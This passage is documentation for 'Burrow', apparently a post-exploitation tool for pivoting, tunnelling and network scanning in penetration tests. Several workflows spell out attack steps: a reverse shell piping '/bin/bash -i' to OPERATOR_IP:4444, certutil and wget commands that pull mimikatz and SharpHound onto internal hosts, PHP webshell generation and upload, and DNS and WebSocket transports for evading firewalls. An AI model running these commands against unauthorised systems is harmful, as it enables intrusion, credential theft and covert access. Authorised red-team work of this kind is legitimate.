| `--remote, -r` | `127.0.0.1:22` | Local target to forward connections to (agent side) |
| `--listen, -l` | | Controller control-plane listen address (enables controller mode) |
| `--expose` | | Controller exposed port forwarded into the agent's `--remote` target |
| `--max-retries` | `10` | Max reconnection attempts before giving up |
| `--cert` / `--key` | | Controller PEM server certificate and private key |
| `--client-ca` | | Controller PEM CA used to verify connector certificates |
| `--client-fp` | | Controller's full SHA-256 pin for the expected connector certificate |
| `--client-cert` / `--client-key` | | Connector PEM certificate and private key |
| `--fp, -f` | | Connector's full SHA-256 pin for the controller certificate |

**Examples:**

```bash
# Controller: trust the connector CA and pin the expected connector certificate
burrow tunnel reverse -l 0.0.0.0:8443 --expose 127.0.0.1:2222 \
  --cert server.pem --key server-key.pem --client-ca ca.pem \
  --client-fp FULL_CONNECTOR_SHA256_FINGERPRINT

# Connector: present the CA-signed certificate and pin the controller certificate
burrow tunnel reverse -c controller.example.com:8443 -r 127.0.0.1:22 \
  --client-cert agent.pem --client-key agent-key.pem \
  --fp FULL_CONTROLLER_SHA256_FINGERPRINT
```

**Expected output:**

```
[*] Reverse tunnel: connecting to attacker.com:8443
[*] Forwarding to 127.0.0.1:22
[+] Connected. Waiting for connections...
[-] Connection lost. Retrying in 2s (attempt 1/10)
[+] Reconnected.
```

---

### `burrow pivot`

Multi-hop pivot chain. Connects through a sequence of intermediate hosts to reach a final target. Each hop is a `host:port` pair. Use `--local-port` to open a local listener that routes through the full chain.

**Flags:**

| Flag | Default | Description |
|------|---------|-------------|
| `--target` | (required) | Final target host |
| `--port, -p` | `8443` | Final target port |
| `--hop` | | Intermediate hop (`host:port`). Repeatable for multi-hop chains. |
| `--local-port` | `0` | Open a local listener on this port. `0` disables the listener. |

**Examples:**

```bash
# Single hop
burrow pivot --target final.host --port 443 --hop hop1:22

# Multi-hop chain
burrow pivot --target final.host --port 443 --hop hop1:22 --hop hop2:443

# With local listener for proxying
burrow pivot --target final.host --port 443 --hop hop1:22 --hop hop2:443 --local-port 1080
```

**Expected output:**

```
[*] Pivot chain:
    local -> hop1:22 -> hop2:443 -> final.host:443
[*] Latency: hop1=12ms, hop2=34ms, final=67ms
[*] Local listener: 127.0.0.1:1080
[+] Ready.
```

---

### `burrow scan`

Network enumeration with service detection. Scans a subnet for reachable hosts, open ports, and running services with version detection.

**Flags:**

| Flag | Default | Description |
|------|---------|-------------|
| `--subnet, -s` | (required) | Subnet to scan (CIDR notation) |
| `--ports, -p` | top 20 common ports | Comma-separated list of ports to scan |
| `--timeout` | `2s` | Per-port connection timeout |
| `--concurrency` | `256` | Max concurrent connections |
| `-v` | (off) | Banner grabbing for version detection |
| `-vv` | (off) | Detailed probes (SMB, RDP negotiation) |
| `-vvv` | (off) | Full raw banner output |

**Verbosity levels:**

| Level | Command | Speed | Detection |
|-------|---------|-------|-----------|
| Quick (default) | `burrow scan -s 10.0.0.0/24` | Fast | Port + service name only |
| Standard | `burrow scan -s 10.0.0.0/24 -v` | Medium | + SSH/HTTP/FTP version from banners |
| Detailed | `burrow scan -s 10.0.0.0/24 -vv` | Slower | + SMB1/SMB2, RDP, protocol negotiation |
| Intensive | `burrow scan -s 10.0.0.0/24 -vvv` | Slowest | Full raw banners for manual analysis |

**Examples:**

```bash
# Quick scan - find live hosts fast
burrow scan -s 10.0.0.0/24

# Standard scan with service versions
burrow scan -s 10.0.0.0/24 -v

# Target specific ports with banners
burrow scan -s 10.0.0.0/24 -p 22,445,3389,5985 -v

# Full enumeration for critical targets
burrow scan -s 10.10.10.0/24 -p 22,80,445,3389,5985,8080 -vv
```

**Expected output (with -v):**

```
[*] Scanning 10.0.0.0/24 [standard mode]

[*] Found 3 host(s) in 2.1s:

  10.0.0.5       Services: [PIVOT]
      22/tcp    open  SSH (OpenSSH 8.9)
      80/tcp    open  HTTP (nginx)
      445/tcp   open  SMB (SMB2/3)

  10.0.0.25     Services:
      22/tcp    open  SSH
      3389/tcp  open  RDP
      5985/tcp  open  WinRM

  10.0.0.50     Services: [PIVOT]
      80/tcp    open  HTTP (Apache)
```

---

### `burrow proxify`

Transparent network proxying for Linux. Runs a command with all its TCP connections redirected through a SOCKS5 proxy, similar to proxychains but without needing proxychains or LD_PRELAY library configuration.

When run as root on Linux, creates a network namespace with a veth pair and iptables NAT rules to transparently redirect traffic through the SOCKS5 proxy. When run as non-root on Linux, uses `burrow-preload.so` (`make build-preload`), which bypasses `127.0.0.0/8` loopback by default unless `BURROW_PROXY_LOOPBACK=1` is set. On macOS, transparent enforcement is unavailable and `--allow-env-only` must be passed explicitly to use `ALL_PROXY`/`HTTP_PROXY` environment variables.

DNS resolution is proxied through the SOCKS5 connection by default in Linux root mode. Use `--no-dns` to disable DNS proxying and use the system resolver instead.

**Root mode (Linux network namespace):**

```bash
# Run nmap through SOCKS5 proxy (root required)
sudo burrow proxify --socks5 127.0.0.1:1080 -- nmap -sT -Pn 10.0.0.0/24

# Run any command through the proxy
sudo burrow proxify --socks5 127.0.0.1:1080 -- curl http://10.0.0.5/
```

**Non-root mode (Linux `LD_PRELOAD`):**

```bash
# Build the preload library first
make build-preload

# Set environment and run
export BURROW_SOCKS5=127.0.0.1:1080
LD_PRELOAD=./build/burrow-preload.so curl http://10.0.0.5/
```

**Flags:**

| Flag | Default | Description |
|------|---------|-------------|
| `--socks5, -s` | (required) | SOCKS5 proxy address (`host:port`) |
| `--no-dns` | `false` | Disable DNS proxying through SOCKS5 (Linux root mode) |
| `--dns-forward` | `8.8.8.8:53` | Upstream DNS server for namespace DNS proxy |
| `--next-hop` | | Upstream SOCKS5 proxy for chaining (Linux root mode only) |
| `--allow-env-only` | `false` | Explicitly allow environment-variable-only proxying on macOS |
| `--quiet, -q` | `false` | Suppress non-error output |
| `--` | | Separator before the command to run |

---

### `burrow proxy dns`

DNS proxy server. Forwards DNS queries to a specified upstream resolver, optionally through a SOCKS5 proxy. Useful for DNS resolution through an agent session when using `burrow proxify` without root.

**Flags:**

| Flag | Default | Description |
|------|---------|-------------|
| `--forward, -f` | (required) | Upstream DNS resolver address (`host:port`) |
| `--socks5, -s` | | SOCKS5 proxy address for DNS resolution |
| `--listen, -l` | `127.0.0.1:5353` | Listen address for DNS proxy |

**Examples:**

```bash
# Forward DNS queries to Google DNS
burrow proxy dns --forward 8.8.8.8:53

# Forward DNS through SOCKS5 proxy to reach internal DNS
burrow proxy dns --forward 10.0.0.1:53 --socks5 127.0.0.1:1080

# Custom listen address
burrow proxy dns --forward 8.8.8.8:53 --listen 0.0.0.0:5353
```

---

### `burrow session rsocks5`

Reverse SOCKS5 — request the agent to start a SOCKS5 listener on its side. The operator connects to the agent's SOCKS5 listener through the yamux session, enabling the operator to route traffic through the agent without needing to set up a local SOCKS5 proxy first.

**Subcommands:**

| Command | Description |
|---------|-------------|
| `burrow session rsocks5 start <session-id> [--listen 0.0.0.0:1080]` | Start reverse SOCKS5 on agent |
| `burrow session rsocks5 stop <session-id>` | Stop reverse SOCKS5 on agent |

**REST API:**

| Method | Path | Description |
|--------|------|-------------|
| `POST` | `/api/sessions/{id}/rsocks5` | Start reverse SOCKS5 (body: `{"listen": "0.0.0.0:1080"}`) |
| `DELETE` | `/api/sessions/{id}/rsocks5` | Stop reverse SOCKS5 |

---

### `burrow session hosts`

Discover hosts reachable through an agent session and generate `/etc/hosts` entries. Calls the scan API on the session, performs reverse DNS lookups, and outputs host entries.

**Flags:**

| Flag | Default | Description |
|------|---------|-------------|
| `--subnet` | (required) | Subnet to scan in CIDR notation (e.g. `10.0.0.0/24`) |
| `--ports` | `22,80,445,3389` | Comma-separated ports to scan |
| `--apply` | `false` | Write discovered hosts to `/etc/hosts` (prompts for confirmation; requires root) |
| `--yes, -y` | `false` | Skip confirmation prompt when using `--apply` |
| `--apply-dry-run` | `false` | Show what would be written to `/etc/hosts` without modifying it |

**Examples:**

```bash
# Show discovered hosts (no file modification)
burrow session hosts session-abc123 --subnet 10.0.0.0/24 --token <api-token>

# Dry-run: show what would be written to /etc/hosts
burrow session hosts session-abc123 --subnet 10.0.0.0/24 --token <api-token> --apply-dry-run

# Write hosts to /etc/hosts (prompts for confirmation; pass -y to skip)
sudo burrow session hosts session-abc123 --subnet 10.0.0.0/24 --token <api-token> --apply
```

---

### `burrow server --daemon`

Run the server as a background daemon. Forks a child process and detaches. Writes a PID file to `~/.burrow/burrow.pid`. Useful for persistent deployments.

> **`--log-file` and an explicit `api_token` are required** when a daemon enables the management API. Store the token in a protected server config; credentials are never written to server logs.

**Example:**

```yaml
# /etc/burrow/server.yaml (protect this file with mode 0600)
api_token: "replace-with-a-strong-random-token"
log_file: "/var/log/burrow.log"
daemon: true
```

```bash
burrow server --config /etc/burrow/server.yaml
```

A systemd unit file is provided at `contrib/burrow-server.service`.

---

### `burrow topology`

Display the current pivot infrastructure from a running Burrow server. Shows all connected agents, active tunnels, routes, and discovered hosts from scan results.

**Flags:**

| Flag | Default | Description |
|------|---------|-------------|
| `--api-url` | `127.0.0.1:9099` | Burrow server URL |
| `--api-token` | | API authentication token |
| `--no-tls` | | Use plain HTTP instead of HTTPS |

**Examples:**

```bash
# Query local server
burrow topology

# Query remote server
burrow topology --api-url 10.0.0.1:9099 --api-token YOUR_TOKEN
```

**Expected output:**

```
[Infrastructure]
└── Burrow Server
    ├── Agent victim01 [DC-HOST]
    │   IPs: 10.10.155.5 | OS: linux | RTT: 1200us
    │   ├── tunnel ● local 127.0.0.1:8080 → 10.10.10.5:445
    │   ├── route 10.10.10.0/24
    │   └── subnet [10.10.10.0/24] (3 hosts)
    │       ├── host 10.10.10.5 [smb,http]
    │       ├── host 10.10.10.25 [ssh,rdp]
    │       └── host 10.10.10.50 [http,winrm]
    └── Agent workstation02
        IPs: 192.168.1.100 | OS: windows | RTT: 800us
        └── tunnel ● local 127.0.0.1:3389 → 192.168.1.50:3389
```

---

### `burrow relay`

Socat-style bidirectional relay. Takes two endpoint specs and relays data between them. Useful for bridging protocols, exposing Unix sockets over TCP, or piping commands.

TLS is enabled by default for TCP specs — the listener generates a self-signed Ed25519 certificate (fingerprint printed on startup) and the connect side skips verification. Use `--no-tls` for plain TCP.

**Usage:**

```bash
burrow relay [--no-tls] <source-spec> <dest-spec>
```

**Flags:**

| Flag | Description |
|------|-------------|
| `--no-tls` | Disable TLS (use plain TCP). TLS is on by default for TCP specs. |

**Endpoint spec types:**

| Spec | Description |
|------|-------------|
| `tcp-listen:<port>` | Listen on all interfaces, given port |
| `tcp-listen:<host>:<port>` | Listen on specific address |
| `tcp-connect:<host>:<port>` | Connect to host:port |
| `udp-listen:<port>` | UDP listener |
| `udp-listen:<host>:<port>` | UDP listener on specific address |
| `udp-connect:<host>:<port>` | UDP connect |
| `unix-listen:<path>` | Listen on Unix domain socket |
| `unix-connect:<path>` | Connect to Unix domain socket |
| `exec:<command>` | Execute command, relay stdio |
| `stdio` | Standard input/output |

**Examples:**

```bash
# TLS relay (default — auto-generated cert)
burrow relay tcp-listen:443 tcp-connect:127.0.0.1:8080

# Plain TCP relay (no TLS)
burrow relay --no-tls tcp-listen:8080 tcp-connect:10.0.0.5:80

# Unix socket to TCP
burrow relay unix-listen:/tmp/relay.sock tcp-connect:10.0.0.5:22

# Pipe command output over TCP
burrow relay stdio tcp-connect:10.0.0.1:4444

# UDP relay (TLS does not apply to UDP)
burrow relay udp-listen:5353 udp-connect:8.8.8.8:53
```

**Expected output:**

```
[*] TLS certificate fingerprint: AB:CD:EF:12:34:56:78:90:...
[*] Relay [TLS]: tcp-listen:443 <-> tcp-connect:127.0.0.1:8080
[*] Connected. Relaying...
```

With `--no-tls`:

```
[*] Relay: tcp-listen:8080 <-> tcp-connect:10.0.0.5:80
[*] Connected. Relaying...
```

---

### Complete Relay Workflow

#### TCP relay bridging two networks

```bash
# Expose an internal service (10.0.0.5:80) on the operator's port 8080
burrow relay tcp-listen:8080 tcp-connect:10.0.0.5:80

# Now connect from anywhere:
curl http://127.0.0.1:8080/
```

#### Unix socket exposure over TCP

```bash
# Expose a local Unix socket (e.g. Docker daemon) over TCP
burrow relay tcp-listen:2375 unix-connect:/var/run/docker.sock

# Use it remotely:
docker -H tcp://127.0.0.1:2375 ps
```

#### Exec relay for reverse shells

```bash
# Operator: listen for incoming shell
burrow relay tcp-listen:4444 stdio

# Target: send shell back
burrow relay stdio tcp-connect:OPERATOR_IP:4444
# Then pipe a shell: /bin/bash -i | burrow relay stdio tcp-connect:OPERATOR_IP:4444
```

#### Chaining relay with tunnel

```bash
# Step 1: forward agent session tunnel to local port
# (inside burrow session use)
burrow> tunnel add local 127.0.0.1:9000 10.0.0.5:8080

# Step 2: relay that local port to another internal host
burrow relay tcp-listen:9001 tcp-connect:127.0.0.1:9000
```

## Typical Workflows

### Agent Through NTLM Proxy

When the target network requires outbound traffic through an authenticating proxy:

```bash
# Basic HTTP proxy
burrow agent -c 10.0.0.1:11601 --proxy-url http://proxy.corp:8080

# NTLM-authenticated proxy (Active Directory environments)
burrow agent -c 10.0.0.1:11601 \
  --proxy-url http://proxy.corp:8080 \
  --proxy-user "DOMAIN\user" \
  --proxy-pass "s3cret" \
  --proxy-ntlm

# NTLM proxy with WebSocket transport
burrow agent -c 10.0.0.1:443 --transport ws \
  --proxy-url http://proxy.corp:8080 \
  --proxy-user "DOMAIN\user" \
  --proxy-pass "s3cret" \
  --proxy-ntlm
```

NTLM proxy auth performs a three-way handshake (Negotiate → Challenge → Auth) over HTTP CONNECT. Works with both HTTP and WebSocket transports.

### STDIO Transport (SSH ProxyCommand)

Use the STDIO transport to tunnel agent traffic through an SSH connection without opening a listening port on the target:

```bash
# ~/.ssh/config
Host target
    HostName 10.10.10.5
    ProxyCommand burrow agent --stdio -c OPERATOR_IP:11601

# Now any SSH connection to 'target' routes through Burrow
ssh target

# Or run directly
ssh -o "ProxyCommand=burrow agent --stdio -c %h:11601" 10.10.10.5
```

### Auto-Bind (Server Configuration)

Auto-bind automatically starts services when an agent connects, eliminating manual setup:

```yaml
# server.yaml
listen: "0.0.0.0:11601"
transport: "raw"
tui: true
auto_bind:
  - action: "socks5"
    listen: "127.0.0.1:1080"
  - transport: "ws"
    action: "tun"
    routes_from_agent: true
```

When any agent connects, a SOCKS5 proxy starts automatically on `127.0.0.1:1080`. When a WebSocket agent connects, TUN starts and the agent's IPs are auto-added as routes.

### Agent-Based Tunneling

```bash
# Operator: start server with TUI (as root for TUN support)
sudo burrow server --tui --webui

# Target: run agent
burrow agent --connect OPERATOR_IP:11601 --fp AB:CD:EF:01

# In TUI: manage sessions, tunnels, routes, and TUN
# Or use CLI:
burrow session use SESSION_ID
burrow> tunnel add local 127.0.0.1:8080 10.0.0.5:80
burrow> tun start
burrow> route add 10.0.0.0/24
burrow> exit
```

### Remote Tunnel — Serve Files / Forward Ports Back to Operator

Remote tunnels make the agent listen on the pivot machine and forward connections back through yamux to the operator's machine. This is essential for serving files to internal hosts that can't reach the operator directly.

**How it works:** The agent opens a listener on the pivot. When an internal host connects, the agent opens a yamux stream back to the server, which dials the target address on the **operator's** machine. Traffic relays bidirectionally through the stream.

**Real-world example:** Serve tools to internal machines through a dual-homed pivot.

```bash
# 1. Operator: start HTTP server with your tools
python3 -m http.server 6969

# 2. Operator: start Burrow server (as root for TUN support)
sudo burrow server --tui --webui

# 3. SSH reverse tunnel for C2 egress (pivot can't reach operator directly)
ssh -R 11601:127.0.0.1:11601 user@10.10.155.5

# 4. Pivot: start agent (connects through SSH tunnel)
./burrow agent --connect 127.0.0.1:11601

# 5. Operator TUI: add remote tunnel
#    This makes the pivot listen on 0.0.0.0:6969 and forward
#    connections back to 127.0.0.1:6969 on the OPERATOR's machine
tunnel add remote 0.0.0.0:6969 127.0.0.1:6969

# 6. From any internal machine (e.g., 10.10.10.15 via evil-winrm):
wget http://10.10.10.5:6969/tools/winPEASx64.exe
curl http://10.10.10.5:6969/tools/SharpHound.exe -o SharpHound.exe
certutil -urlcache -split -f http://10.10.10.5:6969/tools/mimikatz.exe C:\Users\Public\mimikatz.exe
```

**Multiple remote tunnels:** You can stack them. Each gets its own listener on the pivot.

```bash
# Serve files on port 6969
tunnel add remote 0.0.0.0:6969 127.0.0.1:6969

# Forward Responder/Inveigh captures back on port 445
tunnel add remote 0.0.0.0:8445 127.0.0.1:445

# Reverse shell catcher
tunnel add remote 0.0.0.0:4444 127.0.0.1:4444
```

**Key distinction from local tunnels:**
- **Local tunnel** (`tunnel add local`): Operator listens locally, forwards to agent's network. Use for reaching internal services.
- **Remote tunnel** (`tunnel add remote`): Agent listens on pivot, forwards back to operator. Use for serving files, catching shells, receiving data from internal hosts.

### Standalone Port Forwarding

```bash
# No agent needed. Forward local port to internal host.
burrow tunnel local --listen 127.0.0.1:8080 --remote internal.host:80
```

### Pivot Chain Through Multiple Hosts

```bash
# Chain through two intermediate hops to reach final target
# Opens local port 1080 as entry point
burrow pivot --target final.host --port 443 --hop hop1:22 --hop hop2:443 --local-port 1080
```

### Firewall Evasion with WebSocket Transport

```bash
# Operator: listen on 443 with WebSocket transport
burrow server --transport ws --listen 0.0.0.0:443 --mcp-api

# Target: connect back using WebSocket
burrow agent --connect operator.com:443 --transport ws --fp AB:CD:EF:01
```

### DNS Tunnel Through Restrictive Network

```bash
# Operator: DNS tunnel server on port 53
burrow server --transport dns --listen 0.0.0.0:53

# Target: connect via DNS
burrow agent --connect operator.com:53 --transport dns
```

### SOCKS5 Proxy for Tool Routing

```bash
# Start SOCKS5 proxy
burrow proxy socks5 --listen 127.0.0.1:1080

# Route tools through it
curl --socks5 127.0.0.1:1080 http://10.0.0.5/admin
proxychains nmap -sT -p 22,80,443 10.0.0.0/24
```

### HTTP Tunnel Through Egress-Blocked Host

```bash
# Scenario: Target has no outbound connectivity, but you can reach port 8080

# Option A: Deploy Burrow binary on target
# On target:
burrow tunnel server -l 0.0.0.0:8080 -k s3cret

# On attacker:
burrow tunnel client -c http://target:8080/b -k s3cret -l 127.0.0.1:1080
proxychains nmap -sT -Pn 10.10.10.0/24

# Option B: Upload a webshell instead of a binary
# On attacker:
burrow generate webshell --format php --key s3cret -o tunnel.php
# Upload tunnel.php to target web root

# On attacker:
burrow tunnel client -c http://target/tunnel.php -k s3cret -l 127.0.0.1:1080
proxychains nmap -sT -Pn 10.10.10.0/24
```

---

### Complete Multi-Hop Pivot Workflow

A step-by-step example pivoting through two hops to reach an isolated internal network.

#### Step 1: Enumerate the first network

```bash
# Scan the first network from the operator machine
burrow scan --subnet 10.0.0.0/24 --ports 22,80,443,3389,8080
```

#### Step 2: Drop agent on hop1

```bash
# Operator: start server
burrow server --webui
# Note the fingerprint and token

# On hop1 (10.0.0.5): deploy and run agent
burrow agent --connect OPERATOR_IP:11601 --fp AB:CD:EF:01
```

#### Step 3: Scan internal network through hop1

```bash
# Add a route through the hop1 session so operator can reach 192.168.1.0/24
burrow session use SESSION_HOP1 --token <api-token>
burrow> route add 192.168.1.0/24

# Now scan the internal network (traffic routes through the agent)
burrow scan --subnet 192.168.1.0/24 --ports 22,80,443,3306,5432
```

#### Step 4: Set up pivot chain through hop1 to hop2

```bash
# Chain: operator -> hop1 (10.0.0.5:22) -> hop2 (192.168.1.20:22) -> final target
burrow pivot --target 172.16.0.0 --port 443 \
  --hop 10.0.0.5:22 \
  --hop 192.168.1.20:22 \
  --local-port 1080
```

#### Step 5: Open SOCKS5 through the chain

```bash
# The --local-port 1080 above already opens a SOCKS5 entry point.
# Alternatively, start a dedicated SOCKS5 proxy:
burrow proxy socks5 --listen 127.0.0.1:1080
```

#### Step 6: Run tools through proxychains

```bash
# Configure proxychains to use 127.0.0.1:1080
# /etc/proxychains4.conf: socks5 127.0.0.1 1080

proxychains nmap -sT -p 22,80,443,3306 172.16.0.0/24
proxychains curl http://172.16.0.10/admin
proxychains ssh user@172.16.0.10
```

## WebUI Dashboard

Enabled with `--webui` on the server (default `127.0.0.1:9099`, or `--webui=HOST:PORT` for a custom bind address). The server defaults to HTTPS with a self-signed certificate. Startup logs print the WebUI URL without credentials; an auto-generated token is displayed once only on an interactive terminal. Daemon and other non-interactive launches must configure `api_token` explicitly.

Built with self-hosted Alpine.js and Pico CSS (zero external CDN requests). Provides live session management, tunnel/relay creation, routes, topology map, host notes, tunnel profiles, subnet discovery, session labels/locks, team shared notes, and auth token rotation. `GET /api/events` streams live updates via SSE.

### REST API & Multi-Operator RBAC

The REST API runs on `127.0.0.1:9099` by default (customizable via `--webui`) and enforces constant-time HTTP Bearer token authentication (`Authorization: Bearer <token>`).

Multi-operator RBAC can be configured via `--operators-file <path>` (YAML or JSON) with roles `admin`, `operator`, and `viewer`:
- `viewer` tokens are read-only (`403 Forbidden` on mutating endpoints).
- Operators can lock sessions via `POST /api/sessions/{id}/lock` (`409 Conflict` for other non-admin operators).

All endpoints return JSON.

| Method | Path | Description |
|--------|------|-------------|
| `GET` | `/api/sessions` | List all sessions |
| `GET` | `/api/sessions/{id}` | Get session details |
| `GET` | `/api/sessions/{id}/tunnels` | List tunnels for session |
| `POST` | `/api/sessions/{id}/tunnels` | Create tunnel (`local`, `remote`, or `relay`) |
| `DELETE` | `/api/sessions/{id}/tunnels/{tid}` | Remove tunnel |
| `POST` | `/api/sessions/{id}/tunnels/{tid}/stop` | Stop a running tunnel |
| `POST` | `/api/sessions/{id}/tunnels/{tid}/start` | Restart a stopped tunnel |
| `GET` | `/api/sessions/{id}/routes` | List routes for session |
| `POST` | `/api/sessions/{id}/routes` | Add route |
| `DELETE` | `/api/sessions/{id}/routes/{cidr}` | Remove route |
| `GET` | `/api/events` | SSE event stream for live updates |
| `POST` | `/api/sessions/{id}/tun` | Start TUN interface |
| `DELETE` | `/api/sessions/{id}/tun` | Stop TUN interface |
| `POST` | `/api/sessions/{id}/tap` | Start TAP interface |
| `DELETE` | `/api/sessions/{id}/tap` | Stop TAP interface |
| `POST` | `/api/sessions/{id}/socks5` | Start SOCKS5 proxy |
| `DELETE` | `/api/sessions/{id}/socks5` | Stop SOCKS5 proxy |
| `DELETE` | `/api/sessions/{id}` | Kill session (`MsgDie` — permanent exit) |
| `POST` | `/api/sessions/{id}/exec` | Execute command on agent |
| `POST` | `/api/sessions/{id}/download` | Download file from agent |
| `POST` | `/api/sessions/{id}/upload` | Upload file to agent (up to 64 MB) |
| `POST` | `/api/sessions/{id}/upload-chunked` | Chunked upload to agent (up to 64 MB) |
| `POST` | `/api/sessions/{id}/sleep` | Tell agent to disconnect for N seconds |
| `POST` | `/api/sessions/{id}/upgrade` | Push Ed25519-signed binary upgrade to agent |
| `POST` | `/api/sessions/{id}/scan` | Scan subnet from agent (`ports` accepts string or int array) |
| `GET` | `/api/sessions/{id}/scan` | Get scan results |
| `PUT` | `/api/sessions/{id}/label` | Set session label |
| `POST` / `DELETE` | `/api/sessions/{id}/lock` | Lock / unlock session for exclusive operator control |
| `POST` / `GET` | `/api/hosts/{ip}/note` | Add / get note for discovered host |
| `GET` | `/api/topology` | Show recursive multi-hop pivot topology |
| `GET` / `POST` / `DELETE` | `/api/profiles` / `/api/profiles/{name}` | List, save, or delete tunnel profiles |
| `GET` / `POST` | `/api/operators` | List or manage operators (RBAC) |
| `GET` / `POST` | `/api/loot` | List or record shared engagement findings |
| `GET` | `/api/audit` | Query operator audit log |

### Native Go MCP Server (`burrow mcp-server`)

Burrow includes a native in-process Go MCP server (`burrow mcp-server`) that communicates directly with the Burrow REST API using `BURROW_API_URL` and `BURROW_API_TOKEN` from the environment (zero subprocesses, no secrets in argv).

- **Default (read-only):** Exposes `burrow_sessions`, `burrow_session_info`, `burrow_topology`, and `burrow_scan`.
- **Write mode (`--allow-write`):** Also exposes `burrow_tunnels`, `burrow_routes`, and `burrow_socks5`.
- **Flags:** `--api-url` (overrides `BURROW_API_URL`), `--allow-write` (default `false`).

**Create tunnel (POST body):**

```json
{
  "direction": "local",
  "listen": "127.0.0.1:8080",
  "remote": "10.0.0.5:80",
  "protocol": "tcp"
}
```

**Add route (POST body):**

```json
{
  "cidr": "10.0.0.0/24"
}
```

**Start TAP (POST body):**

```json
{
  "cidr": "10.10.10.200/24"
}
```

**Example curl usage (Replace <token> with generated API key):**

```bash
# List sessions
curl -k -H "Authorization: Bearer <token>" https://127.0.0.1:9099/api/sessions

# Create a tunnel
curl -k -X POST https://127.0.0.1:9099/api/sessions/session-abc123/tunnels \
  -H "Authorization: Bearer <token>" \
  -H 'Content-Type: application/json' \
  -d '{"direction":"local","listen":"127.0.0.1:8080","remote":"10.0.0.5:80","protocol":"tcp"}'

# Add a route
curl -k -X POST https://127.0.0.1:9099/api/sessions/session-abc123/routes \
  -H "Authorization: Bearer <token>" \
  -H 'Content-Type: application/json' \
  -d '{"cidr":"10.0.0.0/24"}'

# Remove a tunnel
curl -k -X DELETE https://127.0.0.1:9099/api/sessions/session-abc123/tunnels/tun-001 \
  -H "Authorization: Bearer <token>"

# Remove a route
curl -k -X DELETE https://127.0.0.1:9099/api/sessions/session-abc123/routes/10.0.0.0%2F24 \
  -H "Authorization: Bearer <token>"

# Subscribe to live events
curl -k -H "Authorization: Bearer <token>" https://127.0.0.1:9099/api/events
```

---

## Security Model

**TLS:** The server auto-generates a self-signed Ed25519 certificate on startup and prints its 4-byte short SHA256 fingerprint (e.g. `AB:CD:EF:01`). Pass it to agents with `--fp AB:CD:EF:01` for prefix-match verification, or enable strict mTLS at startup with `--mtls` (and `--client-cert`/`--client-key`/`--ca` on standalone agents). Cleartext transports (`dns`, `doh`, `icmp`) automatically negotiate end-to-end X25519 + ChaCha20-Poly1305 encryption.

**Frame encryption:** Each frame is encrypted independently using X25519 ECDH key exchange, HKDF-SHA256 key derivation, and ChaCha20-Poly1305 or AES-256-GCM AEAD. A 4-byte counter provides anti-replay protection. Keys rotate hourly.

**WebSocket mode:** TLS over HTTPS. Traffic is indistinguishable from normal HTTPS to network observers.

**No plaintext fallback:** Unless `--no-tls` is explicitly passed, all connections use TLS. Fingerprint verification is opt-in but strongly recommended.

---

## Python Companion

The Python package provides an MCP server integration and a FastAPI web dashboard that securely proxies instructions to the compiled Go binary. 

```bash
# Install from project root
pip install -e .
```

This installs:
- `burrow` CLI command (Python execution wrapper around the Go binary)
- `burrow.mcp_server` module for MCP integration
- `burrow.web` FastAPI proxy (Set `BURROW_API_TOKEN` and `BURROW_API_URL` to route correctly to the Go dashboard)

Dependencies: click, rich, pyyaml, pydantic, cryptography, fastapi, uvicorn.

---

## Architecture

```
cmd/burrow/cmd/          CLI (cobra) + TUI (bubbletea)
internal/
  transport/             Transport interface + registry (raw, ws, dns, doh, icmp, http)
  crypto/                X25519 ECDH + ChaCha20-Poly1305/AES-256-GCM
  proxy/                 SOCKS5 + HTTP forward proxy with session routing
  httptunnel/            HTTP tunnel relay (basic + secure modes, server + client + protocol)
    webshell/            Webshell generator (PHP/ASPX/JSP templates)
  tunnel/                Local, remote, and reverse TCP forwarders
  relay/                 Socat-style bidirectional relay
  pivot/                 Multi-hop chain orchestration
  discovery/             Ping sweep + port scanner
  certgen/               Self-signed TLS cert generation (Ed25519) + fingerprint
  mux/                   yamux stream multiplexer for agent sessions
  protocol/              Binary message protocol (12 types, JSON payloads)
  session/               Agent session manager + proxy server + web.SessionProvider
  tun/                   TUN interface with magic IP 240.0.0.0/4 routing
  netstack/              gvisor userspace TCP/IP for agent-side packet termination
  udp/                   UDP port forwarder
  web/                   Embedded WebUI (Alpine.js + Pico CSS) with REST API + SSE
```

---

### TUI Dashboard (`--tui` flag)

Interactive terminal UI dashboard built with bubbletea. Provides a full-screen interface for managing sessions, tunnels, routes, and TUN interfaces without needing to remember CLI flags or API endpoints.

Enabled by passing `--tui` to `burrow server`. When combined with `--webui`, the TUI header displays a clickable link to the WebUI.

**Example:**

```bash
# Start server with TUI dashboard
burrow server --tui

# TUI with WebUI (TUI header shows WebUI link)
burrow server --tui --webui

# TUI with all features
burrow server --tui --webui --mcp-api
```

**Keybindings -- Session List:**

| Key | Action |
|-----|--------|
| `↑` / `k` | Move cursor up |
| `↓` / `j` | Move cursor down |
| `g` / `G` | Jump to top / bottom |
| `Enter` | Enter session detail view |
| `Ctrl+T` | Toggle TUN on/off for selected session |
| `Ctrl+A` | Toggle TAP on/off for selected session |
| `y` | Copy session ID to clipboard |
| `Y` | Copy server fingerprint to clipboard |
| `F` | Copy server fingerprint (short) |
| `l` | Set session label |
| `E` | Export engagement data (JSON) |
| `T` | Show network topology view |
| `Ctrl+R` | Refresh session list |
| `?` | Show help overlay |
| `Ctrl+Q` | Quit |

**Keybindings -- Session Detail:**

| Key | Action |
|-----|--------|
| `q` / `Esc` | Back to session list |
| `Tab` | Switch between Tunnels and Routes tabs |
| `↑` / `k` | Move cursor up |
| `↓` / `j` | Move cursor down |
| `g` / `G` | Jump to top / bottom |
| `t` | Open add tunnel form |
| `r` | Open add route form |
| `u` | Start selected tunnel |
| `Ctrl+N` | Stop selected tunnel |
| `Ctrl+D` | Delete selected tunnel/route |
| `Ctrl+R` | Refresh tunnels/routes |
| `x` | Execute command on agent |
| `w` | Download file from agent |
| `p` | Upload file to agent |
| `o` | View exec history |
| `n` | Open new scan form |
| `N` | View scan results |
| `C` | SOCKS5 chain builder |
| `P` | Tunnel profiles (save/load) |
| `Y` | Copy tunnel/route data |
| `y` | Copy session ID |
| `F` | Copy server fingerprint (short) |
| `Ctrl+T` | Start TUN (prompts for route) / Stop TUN |
| `Ctrl+A` | Start TAP (prompts for IP) / Stop TAP |
| `Ctrl+S` | Toggle SOCKS5 proxy |
| `Ctrl+K` | Kill session (tear down all infrastructure) |
| `?` | Show help overlay |

**Keybindings -- Forms (Add Tunnel / Add Route):**

| Key | Action |
|-----|--------|
| `Tab` / `↓` | Next field |
| `Shift+Tab` / `↑` | Previous field |
